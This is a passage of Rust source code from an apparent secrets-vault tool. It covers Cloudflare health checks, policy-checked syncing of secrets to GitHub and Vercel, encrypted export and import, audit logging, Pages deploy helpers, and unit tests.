                let body = Self::cf_secret_body(name, value);
                send_with_retry(client.put(&base).headers(headers).json(&body)).await?
            }
            "delete" => {
                let name = name.ok_or_else(|| {
                    VaultError::RequiredField("name".into(), script_name.to_string())
                })?;
                let url = format!("{}/{}", base, urlencode(name));
                send_with_retry(client.delete(&url).headers(headers)).await?
            }
            other => return Err(VaultError::UnknownSecretAction(other.to_string())),
        };

        let status = res.status().as_u16();
        let data: Value = res
            .json()
            .await
            .map_err(|e| VaultError::Policy(e.to_string()))?;
        let mut values = Self::cf_secret_values(&secrets);
        if let Some(value) = submitted_value.as_deref() {
            values.push(value);
        }
        let data = scrub_json(&data, &values);

        Ok(ApiResult { status, data })
    }

    // ─── Health Check ─────────────────────────────────────

    /// Probe one read-only endpoint and describe the outcome for a health
    /// message: `(healthy, detail)`, where `detail` is the probe path on success
    /// and Cloudflare's own error text on failure. Never returns credential
    /// material, and never echoes response bodies (the account email is a
    /// scrubbed credential, so it would only ever come back redacted).
    async fn cf_probe(
        &mut self,
        vault_name: &str,
        path: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<(bool, String)> {
        match self
            .cloudflare_api(vault_name, "GET", path, None, ctx)
            .await
        {
            Ok(r) => {
                if !(200..300).contains(&r.status) {
                    return Ok((false, Self::cf_failure_detail(path, r.status, &r.data)));
                }
                // A user-scoped token verify can answer 200 while reporting a
                // dead token; treat any non-active status as a failure.
                if let Some(status) = r
                    .data
                    .get("result")
                    .and_then(|x| x.get("status"))
                    .and_then(|s| s.as_str())
                {
                    if status != "active" {
                        return Ok((false, format!("Token status: {}", status)));
                    }
                }
                Ok((true, format!("verified via GET {}", path)))
            }
            Err(e) => Ok((false, format!("GET {} failed: {}", path, e))),
        }
    }

    /// One-line, value-free description of a Cloudflare failure.
    fn cf_failure_detail(path: &str, status: u16, data: &Value) -> String {
        let msgs: Vec<String> = data
            .get("errors")
            .and_then(|e| e.as_array())
            .map(|arr| {
                arr.iter()
                    .filter_map(|e| e.get("message").and_then(|m| m.as_str()))
                    .map(|s| s.to_string())
                    .collect()
            })
            .unwrap_or_default();
        if msgs.is_empty() {
            format!("GET {} failed with HTTP {}", path, status)
        } else {
            format!(
                "GET {} failed with HTTP {}: {}",
                path,
                status,
                msgs.join(", ")
            )
        }
    }

    /// Verify one Cloudflare credential set without exposing it.
    ///
    /// Probes are tried in order of how much they prove about the operations
    /// Vaultly actually performs, and the first success wins. The user-level
    /// endpoint is probed LAST on purpose: account-scoped API tokens are
    /// rejected there with HTTP 401 even when every account operation works,
    /// so trusting it alone reported healthy credentials as broken.
    pub async fn health_check(
        &mut self,
        vault_name: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<(bool, String)> {
        self.op(ctx, Operation::CfApi, vault_name)?;
        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(
            vault_name,
            &secrets,
            &[
                "CLOUDFLARE_API_TOKEN",
                "CLOUDFLARE_EMAIL",
                "CLOUDFLARE_API_KEY",
                "CLOUDFLARE_ACCOUNT_ID",
            ],
        )?;
        let token = secrets.get("CLOUDFLARE_API_TOKEN").and_then(|v| v.as_str());
        let email = secrets.get("CLOUDFLARE_EMAIL").and_then(|v| v.as_str());
        let api_key = secrets.get("CLOUDFLARE_API_KEY").and_then(|v| v.as_str());
        let account_id = secrets
            .get("CLOUDFLARE_ACCOUNT_ID")
            .and_then(|v| v.as_str());

        if token.is_none() && !(email.is_some() && api_key.is_some()) {
            return Ok((
                false,
                format!(
                    "No Cloudflare credentials in '{}'. Need CLOUDFLARE_API_TOKEN or CLOUDFLARE_EMAIL + CLOUDFLARE_API_KEY.",
                    vault_name
                ),
            ));
        }

        let mut probes: Vec<String> = Vec::new();
        if let Some(id) = account_id {
            probes.push(format!("/accounts/{}", urlencode(id)));
        }
        probes.push("/zones?per_page=1".to_string());
        probes.push(if token.is_some() {
            "/user/tokens/verify".to_string()
        } else {
            "/user".to_string()
        });

        let mut failures: Vec<String> = Vec::new();
        for path in probes {
            let (ok, detail) = self.cf_probe(vault_name, &path, ctx).await?;
            if ok {
                return Ok((true, format!("Credential is valid ✓ ({})", detail)));
            }
            failures.push(detail);
        }
        Ok((
            false,
            format!("Credential is not usable: {}", failures.join("; ")),
        ))
    }

    // ─── GitHub secret sync ─────────────────────────────
    //
    // Brokered copy of one vault credential into a GitHub Actions repository
    // secret. The value travels vault -> `gh` child stdin only; it is never
    // returned to the caller, logged, or placed on a command line. Names are
    // strictly validated so agent-controlled inputs cannot reshape the fixed
    // `gh secret set` invocation. `gh` authenticates with the human's existing
    // login (keychain/credential helper), so no GitHub token is stored in any
    // vault for this operation.

    /// Validate `owner/repo` without accepting flags, paths, or URLs.
    fn validate_github_repo(repo: &str) -> Result<()> {
        let valid_part = |part: &str| {
            !part.is_empty()
                && part.len() <= 100
                && part
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.')
        };
        match repo.split_once('/') {
            Some((owner, name)) if valid_part(owner) && valid_part(name) => Ok(()),
            _ => Err(VaultError::Policy(
                "GitHub repo must look like 'owner/name' (letters, numbers, '-', '_', '.')".into(),
            )),
        }
    }

    /// Validate a GitHub Actions secret name (uppercase, digits, underscore).
    fn validate_github_secret_name(name: &str) -> Result<()> {
        if name.len() <= 64
            && !name.is_empty()
            && name
                .chars()
                .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_')
        {
            Ok(())
        } else {
            Err(VaultError::Policy(
                "GitHub secret name must be 1-64 chars of A-Z, 0-9, '_'".into(),
            ))
        }
    }

    /// Validate a GitHub environment name (letters, numbers, '-', '_').
    fn validate_github_env(env: &str) -> Result<()> {
        if !env.is_empty()
            && env.len() <= 100
            && env
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
        {
            Ok(())
        } else {
            Err(VaultError::Policy(
                "GitHub environment must be 1-100 chars of letters, numbers, '-', '_'".into(),
            ))
        }
    }

    /// Copy one credential from a vault into a GitHub Actions repository
    /// secret. Returns names-only status; the value is never exposed.
    pub async fn sync_github_secret(
        &mut self,
        source_vault: &str,
        source_key: &str,
        repo: &str,
        secret_name: &str,
        env: Option<&str>,
        ctx: Option<&CallerContext>,
    ) -> Result<String> {
        self.op(ctx, Operation::GithubSync, source_vault)?;
        Self::validate_github_repo(repo)?;
        Self::validate_github_secret_name(secret_name)?;
        // Environment secrets shadow repo secrets for jobs pinned to that
        // environment; syncing the repo copy alone leaves CI broken.
        if let Some(env) = env {
            Self::validate_github_env(env)?;
        }
        if source_key.trim().is_empty() || source_key.chars().any(|c| c.is_control()) {
            return Err(VaultError::Policy("source key name is invalid".into()));
        }
        if !self.sync_target_allowed(ctx, source_key, repo) {
            return Err(VaultError::Policy(
                "GitHub sync destination or source key is not allowed by the agent policy".into(),
            ));
        }
        let key = self.require_unlocked_copy()?;
        if self
            .store
            .get_secret_meta(source_vault, &key)?
            .iter()
            .any(|(name, meta)| name == source_key && meta.expired)
        {
            return Err(VaultError::Policy(
                "The source credential has expired".into(),
            ));
        }
        let secrets = self.read_secrets(source_vault)?;
        let value = secrets
            .get(source_key)
            .and_then(|v| v.as_str())
            .ok_or_else(|| VaultError::SecretNotFound(source_key.into(), source_vault.into()))?;
        if value.is_empty() {
            return Err(VaultError::Policy("source credential is empty".into()));
        }
        // Borrow as &str so the scrubber never clones the value.
        let secret_values = [value];
        self.audit(
            "GITHUB_SYNC",
            &format!(
                "vault={} key={} repo={} env={} secret={}",
                source_vault,
                source_key,
                repo,
                env.unwrap_or("-"),
                secret_name
            ),
            ctx,
        );
        // Invoke `gh` directly: validated names are argv values, and the
        // credential is written only to the child's stdin. Neither the value
        // nor a shell interpolation appears in any process environment.
        let mut args = vec![
            "secret".to_string(),
            "set".to_string(),
            secret_name.to_string(),
            "--repo".to_string(),
            repo.to_string(),
        ];
        if let Some(env) = env {
            args.push("--env".to_string());
            args.push(env.to_string());
        }
        // `gh` authenticates via the human's config file (~/.config/gh); the
        // spawn environment is otherwise cleared, so HOME must be restored.
        let mut child_env = Vec::new();
        if let Some(home) = std::env::var_os("HOME") {
            child_env.push(("HOME".to_string(), home.to_string_lossy().into_owned()));
        }
        let result = self
            .spawn("gh", &args, &child_env, None, 120_000, Some(value))
            .await
            .map_err(|e| VaultError::Policy(format!("GitHub sync failed to start: {}", e)))?;
        // Scrub before any error text can reach the caller.
        let stdout = scrub_output(&result.stdout, &secret_values);
        let stderr = scrub_output(&result.stderr, &secret_values);
        if stdout != result.stdout || stderr != result.stderr {
            self.audit(
                "SCRUB",
                "Scrubbed secret values from GitHub sync output",
                ctx,
            );
        }
        if result.code != 0 {
            return Err(VaultError::CommandFailed(
                format!(
                    "GitHub secret sync to '{}/{}' (env {})",
                    repo,
                    secret_name,
                    env.unwrap_or("-")
                ),
                result.code,
                failure_output_detail(&stdout, &stderr),
            ));
        }
        Ok(format!(
            "Synced '{}' from vault '{}' to GitHub secret '{}/{}' (env {}, value never shown)",
            source_key,
            source_vault,
            repo,
            secret_name,
            env.unwrap_or("-")
        ))
    }

    /// Copy one vault credential into a Vercel project environment variable.
    /// The value travels vault -> Vercel only; it is never returned, logged,
    /// or placed on a command line. The same vault must hold `VERCEL_TOKEN`.
    #[allow(clippy::too_many_arguments)]
    pub async fn sync_vercel_env(
        &mut self,
        source_vault: &str,
        source_key: &str,
        project: &str,
        env_name: Option<&str>,
        target: &str,
        team_id: Option<&str>,
        ctx: Option<&CallerContext>,
    ) -> Result<String> {
        self.op(ctx, Operation::SecretSync, source_vault)?;
        let project = Self::validate_vercel_slug(project, "project")?;
        let env_name = env_name.unwrap_or(source_key);
        if env_name.is_empty()
            || env_name.len() > 128
            || !env_name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
        {
            return Err(VaultError::Policy("invalid Vercel environment name".into()));
        }
        let target = target.trim();
        if !matches!(target, "production" | "preview" | "development") {
            return Err(VaultError::Policy(
                "Vercel target must be production, preview, or development".into(),
            ));
        }
        if let Some(team) = team_id {
            Self::validate_vercel_slug(team, "team id")?;
        }
        if !self.sync_target_allowed(ctx, source_key, &project) {
            return Err(VaultError::Policy(
                "Vercel sync destination or source key is not allowed by the agent policy".into(),
            ));
        }
        if source_key.trim().is_empty() || source_key.chars().any(char::is_control) {
            return Err(VaultError::Policy("source key name is invalid".into()));
        }

        let key = self.require_unlocked_copy()?;
        if self
            .store
            .get_secret_meta(source_vault, &key)?
            .iter()
            .any(|(name, meta)| name == source_key && meta.expired)
        {
            return Err(VaultError::Policy(
                "The source credential has expired".into(),
            ));
        }
        let secrets = self.read_secrets(source_vault)?;
        let value = secrets
            .get(source_key)
            .and_then(|v| v.as_str())
            .ok_or_else(|| VaultError::SecretNotFound(source_key.into(), source_vault.into()))?;
        let token = secrets
            .get("VERCEL_TOKEN")
            .and_then(|v| v.as_str())
            .filter(|t| !t.is_empty())
            .ok_or_else(|| {
                VaultError::SecretNotFound("VERCEL_TOKEN".into(), source_vault.into())
            })?;
        if value.is_empty() {
            return Err(VaultError::Policy("source credential is empty".into()));
        }

        self.audit(
            "VERCEL_SYNC",
            &format!(
                "vault={} key={} project={} env={} target={}",
                source_vault, source_key, project, env_name, target
            ),
            ctx,
        );

        let mut url = format!(
            "{}/v10/projects/{}/env?upsert=true",
            self.vercel_base,
            urlencode(&project)
        );
        if let Some(team) = team_id {
            url.push_str(&format!("&teamId={}", urlencode(team)));
        }
        let body = serde_json::json!({
            "key": env_name,
            "value": value,
            "type": "encrypted",
            "target": [target],
        });
        let client = reqwest::Client::new();
        let res = send_with_retry(client.post(&url).bearer_auth(token).json(&body))
            .await
            .map_err(|e| VaultError::Policy(format!("Vercel request failed: {}", e)))?;
        let status = res.status().as_u16();
        let text = res.text().await.unwrap_or_default();
        let scrubbed = scrub_output(&text, &[value, token]);
        if !(200..300).contains(&status) {
            let detail: String = scrubbed.chars().take(400).collect();
            return Err(VaultError::Policy(format!(
                "Vercel environment sync failed (HTTP {status}): {detail}"
            )));
        }
        Ok(format!(
            "Synced '{}' from vault '{}' to Vercel project '{}' env '{}' ({}) — value never shown",
            source_key, source_vault, project, env_name, target
        ))
    }

    /// Vercel project names and team ids are URL path/query components; keep
    /// them to a conservative set so nothing can inject path segments.
    fn validate_vercel_slug(value: &str, label: &str) -> Result<String> {
        let v = value.trim();
        if v.is_empty()
            || v.len() > 100
            || !v
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
        {
            return Err(VaultError::Policy(format!("invalid Vercel {label}")));
        }
        Ok(v.to_string())
    }

    // ─── Backup / Restore ─────────────────────────────────

    pub fn get_encrypted_vaults(&self) -> Map<String, Value> {
        self.store.get_encrypted_vaults()
    }
    /// Fail-closed variant for backup creation: any unreadable or corrupt
    /// vault aborts the backup instead of producing a partial archive.
    pub fn try_get_encrypted_vaults(&self) -> Result<Map<String, Value>> {
        self.store.try_get_encrypted_vaults()
    }
    /// KDF material (salt/verifier) for a backup, so the backup can be restored
    /// into a fresh VAULTLY_DIR with only the master password.
    pub fn get_config_for_backup(&self) -> Result<crate::crypto::VaultConfig> {
        self.store.get_config_for_backup()
    }
    /// Verify a candidate password against the store's own verifier before it
    /// is reused for encrypted export/import.
    pub fn verify_master_password(&self, password: &str) -> Result<bool> {
        if password.is_empty() {
            return Ok(false);
        }
        let config = self.store.load_config()?;
        let key = derive_key(password, &config.salt)?;
        Ok(verify_password(&config.verifier, &key))
    }
    /// Install backup KDF material into an uninitialized store.
    pub fn restore_config(&self, config: &crate::crypto::VaultConfig) -> Result<()> {
        self.store.restore_config(config)
    }
    pub fn restore_encrypted_vaults(&mut self, vaults: &Map<String, Value>) -> Result<usize> {
        let count = self.store.restore_encrypted_vaults(vaults)?;
        self.audit("RESTORE", &format!("{} vaults restored", count), None);
        Ok(count)
    }

    pub fn update_backup_meta(&mut self, worker_url: &str) -> Result<()> {
        self.store.update_backup_meta(worker_url)
    }

    // ─── Encrypted Export / Import ─────────────────────────

    /// Export a vault as an encrypted, portable blob. The blob carries its own
    /// salt and can be imported by any vaultly instance that knows the master
    /// password. `password` is used transiently to derive a fresh key and is
    /// never stored.
    pub fn export_encrypted(
        &mut self,
        vault_name: &str,
        password: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<crate::crypto::EncryptedExport> {
        if let Some(ctx) = ctx {
            self.op(Some(ctx), Operation::ReadKeys, vault_name)?;
        }
        let key = self.require_unlocked_copy()?;
        let entries = self.store.get_secret_entries(vault_name, &key)?;
        if entries.is_empty() {
            return Err(VaultError::VaultEmpty(vault_name.to_string()));
        }
        let blob = crate::crypto::encrypt_export(&entries, password)?;
        self.audit(
            "EXPORT",
            &format!("{}/{} keys", vault_name, entries.len()),
            ctx,
        );
        Ok(blob)
    }

    /// Import an encrypted export blob into a target vault. The blob is
    /// decrypted with `password` + its embedded salt, then each secret is
    /// re-encrypted and stored under `target_vault`.
    pub fn import_encrypted(
        &mut self,
        blob: &crate::crypto::EncryptedExport,
        password: &str,
        target_vault: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<usize> {
        let entries = crate::crypto::decrypt_export(blob, password)?;
        if entries.is_empty() {
            return Err(VaultError::VaultEmpty("export".into()));
        }
        let vault = if target_vault.is_empty() {
            "imported"
        } else {
            target_vault
        };
        if let Some(ctx) = ctx {
            self.op(Some(ctx), Operation::Write, vault)?;
        }
        let count = entries.len();
        for (key, entry) in &entries {
            let key_material = self.require_unlocked_copy()?;
            self.store
                .set_secret(vault, key, &entry.value, &key_material)?;
        }
        self.audit(
            "IMPORT_ENCRYPTED",
            &format!("{}/{} keys", vault, count),
            ctx,
        );
        Ok(count)
    }

    // ─── Audit ────────────────────────────────────────────

    pub fn get_audit_log(&self, lines: usize) -> Vec<String> {
        let path = self.store.audit_log_path();
        let Ok(raw) = fs::read_to_string(&path) else {
            return vec![];
        };
        let entries: Vec<&str> = raw.lines().collect();
        entries
            .iter()
            .rev()
            .take(lines)
            .rev()
            .map(|s| s.to_string())
            .collect()
    }

    pub fn audit(&mut self, action: &str, detail: &str, ctx: Option<&CallerContext>) {
        let caller = match ctx {
            Some(c) => match c.caller {
                crate::policy::Caller::Agent => "agent",
                crate::policy::Caller::Human => "human",
            },
            None => "human",
        };
        let entry = AuditEntry {
            ts: chrono::Utc::now().to_rfc3339_opts(chrono::SecondsFormat::Millis, true),
            action: action.to_string(),
            detail: detail.to_string(),
            caller: caller.to_string(),
            agent: ctx.and_then(|c| c.agent_name.clone()),
        };
        // Serialize through AuditEntry, then append through the same chained,
        // rotation-aware writer used by the store so agent audit lines are
        // covered by the hash chain too.
        let entry_val = serde_json::to_value(&entry).unwrap_or(serde_json::Value::Null);
        if let Err(e) = self.store.append_audit_line(&entry_val) {
            eprintln!("⚠ Vaultly: failed to write audit entry: {e}");
        }
    }
}

fn same_target_identity(left: &DeploymentTarget, right: &DeploymentTarget) -> bool {
    left.provider == right.provider
        && left.vault == right.vault
        && left.account_id == right.account_id
        && left.project == right.project
        && left.project_dir == right.project_dir
        && left.build_command == right.build_command
        && left.output_dir == right.output_dir
        && left.branch == right.branch
        && left.worker_package_deploy == right.worker_package_deploy
}

async fn finish_output(task: &mut tokio::task::JoinHandle<(Vec<u8>, bool)>) -> (Vec<u8>, bool) {
    match tokio::time::timeout(Duration::from_secs(1), &mut *task).await {
        Ok(Ok(output)) => output,
        _ => {
            task.abort();
            (Vec::new(), true)
        }
    }
}

async fn read_capped(stream: &mut (impl AsyncRead + Unpin)) -> (Vec<u8>, bool) {
    let mut buf: Vec<u8> = Vec::with_capacity(64 * 1024);
    let mut chunk = [0u8; 8192];
    let mut truncated = false;
    loop {
        let n = match stream.read(&mut chunk).await {
            Ok(0) => break,
            Ok(n) => n,
            Err(_) => break,
        };
        if buf.len() < MAX_BUFFER {
            let room = MAX_BUFFER - buf.len();
            buf.extend_from_slice(&chunk[..n.min(room)]);
        } else {
            truncated = true;
        }
    }
    (buf, truncated)
}

fn fmt_buf(buf: Vec<u8>, truncated: bool) -> String {
    let mut s = String::from_utf8_lossy(&buf).to_string();
    if truncated {
        s.push_str("\n...(output truncated at 5MB)");
    }
    s
}

/// Number of attempts (including the first) for Cloudflare/network requests
/// before a transient failure is surfaced to the caller.
const CF_MAX_ATTEMPTS: u32 = 3;

fn retry_delay_ms(attempt: u32) -> u64 {
    // Exponential backoff: 200ms, 400ms — capped at 2s.
    (200u64 * (1u64 << attempt.saturating_sub(1))).min(2000)
}

fn is_transient_request_err(e: &reqwest::Error) -> bool {
    e.is_connect() || e.is_timeout() || e.is_body()
}

struct DeployFile {
    relative: String,
    hash: String,
    bytes: Vec<u8>,
}

fn collect_deploy_files(root: &Path) -> Result<Vec<DeployFile>> {
    let root_meta = fs::symlink_metadata(root)?;
    if root_meta.file_type().is_symlink() {
        return Err(VaultError::Policy(
            "Pages output directory must not be a symlink".into(),
        ));
    }
    let _canonical_root = fs::canonicalize(root)?;
    let mut paths = Vec::new();
    collect_deploy_paths(root, root, &mut paths)?;
    let mut files = Vec::with_capacity(paths.len());
    for (relative, path) in paths {
        let bytes = fs::read(&path)?;
        if bytes.len() > 25 * 1024 * 1024 {
            return Err(VaultError::Policy(format!(
                "Pages asset '{}' exceeds the 25 MiB file limit",
                relative
            )));
        }
        let hash = pages_asset_hash(&relative, &bytes);
        files.push(DeployFile {
            relative,
            hash,
            bytes,
        });
    }
    Ok(files)
}

/// Match Wrangler's Pages Direct Upload asset key algorithm:
/// BLAKE3(base64(file bytes) + file extension), truncated to 32 hex chars.
fn pages_asset_hash(relative: &str, bytes: &[u8]) -> String {
    let encoded = base64::engine::general_purpose::STANDARD.encode(bytes);
    let extension = Path::new(relative)
        .extension()
        .and_then(|value| value.to_str())
        .unwrap_or("");
    let mut input = encoded;
    input.push_str(extension);
    hex::encode(blake3::hash(input.as_bytes()).as_bytes())[..32].to_string()
}

/// Paths Wrangler excludes from the Pages static asset manifest.
fn pages_asset_ignored(rel: &str) -> bool {
    matches!(
        rel,
        "_worker.js"
            | "_worker.js/index.js"
            | "_headers"
            | "_redirects"
            | "_routes.json"
            | "functions"
            | ".DS_Store"
            | "node_modules"
            | ".git"
            | ".env"
            | ".dev.vars"
            | ".npmrc"
    ) || rel.starts_with("_worker.js/")
        || rel.starts_with("functions/")
        || rel.starts_with("node_modules/")
        || rel.starts_with(".git/")
        || rel.starts_with(".env.")
        || rel.starts_with(".dev.vars.")
        || rel.starts_with(".npmrc.")
}

/// Build the multipart blob Cloudflare expects in the `_worker.bundle` field
/// of a Pages deployment: a `metadata` part describing the ES module entry
/// and a file part with the bundled JavaScript.
fn build_pages_worker_bundle(
    js: &[u8],
    compatibility_date: Option<&str>,
    compatibility_flags: &[String],
) -> Result<(String, Vec<u8>)> {
    let boundary = format!(
        "----vaultly-worker-{}",
        hex::encode(&blake3::hash(js).as_bytes()[..8])
    );
    let metadata = serde_json::json!({
        "main_module": "index.js",
        "compatibility_date": compatibility_date.unwrap_or("2024-01-01"),
        "compatibility_flags": compatibility_flags,
    });
    let mut body = Vec::with_capacity(js.len() + 512);
    body.extend_from_slice(
        format!(
            "--{b}\r\nContent-Disposition: form-data; name=\"metadata\"\r\nContent-Type: application/json\r\n\r\n{}\r\n",
            metadata,
            b = boundary
        )
        .as_bytes(),
    );
    body.extend_from_slice(
        format!(
            "--{b}\r\nContent-Disposition: form-data; name=\"index.js\"; filename=\"index.js\"\r\nContent-Type: application/javascript\r\n\r\n",
            b = boundary
        )
        .as_bytes(),
    );
    body.extend_from_slice(js);
    body.extend_from_slice(format!("\r\n--{}--\r\n", boundary).as_bytes());
    Ok((boundary, body))
}

/// Locate a Pages worker bundle in the build output: the pre-bundled single
/// file emitted by `scripts/bundle-worker.mjs`, or a plain `_worker.js` file.
fn collect_pages_worker(output_dir: &Path) -> Result<Option<Vec<u8>>> {
    for candidate in ["worker.bundle.js", "_worker.js"] {
        let path = output_dir.join(candidate);
        if path.is_file() {
            let bytes = fs::read(&path)?;
            if bytes.len() > 25 * 1024 * 1024 {
                return Err(VaultError::Policy(format!(
                    "Pages worker '{}' exceeds the 25 MiB file limit",
                    candidate
                )));
            }
            return Ok(Some(bytes));
        }
    }
    // A `_worker.js/` directory without a pre-bundled file cannot be uploaded
    // safely: bundling Nitro's chunk graph would require reimplementing esbuild.
    if output_dir.join("_worker.js").is_dir() {
        return Err(VaultError::Policy(
            "Pages output contains a _worker.js/ directory but no dist/worker.bundle.js. \
             Add a build step that bundles the Nitro worker into a single ESM file."
                .into(),
        ));
    }
    Ok(None)
}

fn collect_deploy_paths(
    root: &Path,
    current: &Path,
    out: &mut Vec<(String, PathBuf)>,
) -> Result<()> {
    for entry in fs::read_dir(current)? {
        let entry = entry?;
        let path = entry.path();
        let meta = fs::symlink_metadata(&path)?;
        let rel = path
            .strip_prefix(root)
            .map_err(|e| VaultError::Policy(e.to_string()))?
            .to_string_lossy()
            .replace(std::path::MAIN_SEPARATOR, "/");
        // Wrangler excludes these from the static asset manifest: they are
        // configuration/worker inputs, not assets. Uploading them as assets
        // (as older Vaultly versions did) is inert at best and leaks the
        // Nitro worker source at worst.
        if pages_asset_ignored(&rel) {
            continue;
        }
        if meta.file_type().is_symlink() {
            return Err(VaultError::Policy(format!(
                "Pages output contains unsupported symlink '{}'",
                path.display()
            )));
        }
        if meta.is_dir() {
            collect_deploy_paths(root, &path, out)?;
        } else if meta.is_file() {
            out.push((rel, path));
        }
    }
    out.sort_by(|a, b| a.0.cmp(&b.0));
    Ok(())
}

fn content_type(path: &str) -> &'static str {
    match Path::new(path)
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
    {
        "html" => "text/html; charset=utf-8",
        "css" => "text/css; charset=utf-8",
        "js" | "mjs" => "application/javascript; charset=utf-8",
        "json" | "map" => "application/json; charset=utf-8",
        "svg" => "image/svg+xml",
        "png" => "image/png",
        "jpg" | "jpeg" => "image/jpeg",
        "gif" => "image/gif",
        "webp" => "image/webp",
        "ico" => "image/x-icon",
        "txt" => "text/plain; charset=utf-8",
        "xml" => "application/xml",
        "woff" => "font/woff",
        "woff2" => "font/woff2",
        "wasm" => "application/wasm",
        _ => "application/octet-stream",
    }
}

/// Send a request with bounded retry + exponential backoff on transient
/// network errors and HTTP 5xx responses. Requests with buffered (JSON)
/// bodies are cloneable, so each attempt re-sends an identical request.
async fn send_with_retry(request: reqwest::RequestBuilder) -> Result<reqwest::Response> {
    let mut attempt: u32 = 0;
    loop {
        attempt += 1;
        let candidate = request.try_clone().ok_or_else(|| {
            VaultError::CloudflareResponse("request body is not retryable".into())
        })?;
        match candidate.send().await {
            Ok(res) if res.status().is_server_error() && attempt < CF_MAX_ATTEMPTS => {
                tokio::time::sleep(std::time::Duration::from_millis(retry_delay_ms(attempt))).await;
            }
            Ok(res) => return Ok(res),
            Err(e) if attempt < CF_MAX_ATTEMPTS && is_transient_request_err(&e) => {
                tokio::time::sleep(std::time::Duration::from_millis(retry_delay_ms(attempt))).await;
            }
            Err(e) => return Err(VaultError::CloudflareRequest(e)),
        }
    }
}

/// Send a non-retryable request exactly once.
///
/// Use this for mutating requests whose body is not cloneable or whose retry
/// could create a duplicate remote resource.
async fn send_once(request: reqwest::RequestBuilder) -> Result<reqwest::Response> {
    request.send().await.map_err(VaultError::CloudflareRequest)
}

/// Return a small, secret-free summary of a Cloudflare API error response.
/// Cloudflare's response envelope is safe to inspect, but the full body should
/// never be forwarded to an agent because providers can add arbitrary fields.
fn cloudflare_response_detail(data: &Value) -> String {
    for key in ["errors", "messages"] {
        let Some(entries) = data.get(key).and_then(Value::as_array) else {
            continue;
        };

        let details: Vec<String> = entries
            .iter()
            .take(3)
            .filter_map(|entry| {
                let message = entry.get("message").and_then(Value::as_str)?;
                let code = entry.get("code").and_then(Value::as_u64);
                let message: String = message.chars().take(240).collect();
                Some(match code {
                    Some(code) => format!("{} ({})", message, code),
                    None => message,
                })
            })
            .collect();

        if !details.is_empty() {
            return details.join("; ");
        }
    }

    "Cloudflare returned no error details".into()
}

pub fn urlencode(s: &str) -> String {
    s.chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || "-_.~".contains(c) {
                c.to_string()
            } else {
                let mut buf = [0u8; 4];
                let bytes = c.encode_utf8(&mut buf).as_bytes();
                bytes.iter().map(|b| format!("%{:02X}", b)).collect()
            }
        })
        .collect()
}

#[cfg(test)]
mod tests {
    #[test]
    fn cf_secret_body_includes_the_type_cloudflare_requires() {
        // Regression: the body used to be {name, text} with no `type`, and
        // Cloudflare rejected it with "unsupported type ''". A secret set through
        // `vaultly cf secrets --set` could therefore never succeed.
        let body = VaultEngine::cf_secret_body("GITHUB_CLIENT_ID", "Iv1.abc123");
        assert_eq!(body["name"], "GITHUB_CLIENT_ID");
        assert_eq!(body["text"], "Iv1.abc123");
        assert_eq!(
            body["type"], "secret_text",
            "Cloudflare rejects a secret with no type"
        );
    }

    #[test]
    fn cf_secret_body_sends_no_unexpected_fields() {
        let body = VaultEngine::cf_secret_body("K", "v");
        let keys: Vec<&String> = body.as_object().expect("object").keys().collect();
        assert_eq!(keys.len(), 3, "unexpected fields: {keys:?}");
    }

    use super::*;
    use crate::policy::{Caller, CallerContext};
    use std::fs as std_fs;
    use std::sync::atomic::{AtomicU64, Ordering};

    const PASSWORD: &str = "test-master-password";

    fn agent_ctx() -> CallerContext {
        CallerContext {
            caller: Caller::Agent,
            agent_name: Some("test-agent".into()),
            session_id: None,
        }
    }

    #[test]
    fn trusted_executable_resolution_rejects_missing_binary() {
        assert!(VaultEngine::resolve_trusted_executable("vaultly-no-such-executable").is_err());
    }

    fn grant_op(engine: &mut VaultEngine, operation: Operation) {
        engine.set_agent_policies(vec![crate::policy::AgentPolicy {
            name: "test-agent".into(),
            allowed_vaults: crate::policy::AllowedVaults::All,
            allowed_operations: crate::policy::AllowedOperations::List(vec![operation]),
            roles: Default::default(),
            vault_roles: Default::default(),
            max_ops_per_minute: 60,
            allowed_sync_keys: None,
            allowed_sync_destinations: None,
            created_at: "2020-01-01T00:00:00Z".into(),
        }]);
    }

    fn grant_vercel_ops(engine: &mut VaultEngine) {
        engine.set_agent_policies(vec![crate::policy::AgentPolicy {
            name: "test-agent".into(),
            allowed_vaults: crate::policy::AllowedVaults::All,
            allowed_operations: crate::policy::AllowedOperations::List(vec![
                Operation::Write,
                Operation::SecretSync,
            ]),
            roles: Default::default(),
            vault_roles: Default::default(),
            max_ops_per_minute: 60,
            allowed_sync_keys: None,
            allowed_sync_destinations: None,
            created_at: "2020-01-01T00:00:00Z".into(),
        }]);
    }

    static TEST_COUNTER: AtomicU64 = AtomicU64::new(0);

    fn temp_dir() -> PathBuf {
        let id = TEST_COUNTER.fetch_add(1, Ordering::SeqCst);
        let d = std::env::temp_dir().join(format!("vaultly-rs-test-{}-{}", std::process::id(), id));
        let _ = std_fs::remove_dir_all(&d);
        std_fs::create_dir_all(&d).unwrap();
        d
    }

    fn setup() -> (VaultEngine, PathBuf) {
        let dir = temp_dir();
        let mut engine = VaultEngine::with_dir(None, dir.clone());
        engine.store.init_vault(PASSWORD).unwrap();
        engine.unlock(PASSWORD).unwrap();
        (engine, dir)
    }

    #[test]
    fn failure_output_detail_combines_both_streams() {
        let detail = failure_output_detail("guard refused: pending migrations", "npm ERR! exit 1");
        assert!(detail.contains("stdout: guard refused: pending migrations"));
        assert!(detail.contains("stderr: npm ERR! exit 1"));
    }

    #[test]
    fn failure_output_detail_skips_empty_streams() {
        assert_eq!(failure_output_detail("", ""), "No output returned");
        assert_eq!(
            failure_output_detail("only stdout", "  \n "),
            "stdout: only stdout"
        );
    }

    #[test]
    fn failure_output_detail_tails_long_output() {
        let long = "x".repeat(FAILURE_OUTPUT_CHARS + 100);
        let detail = failure_output_detail(&long, "");
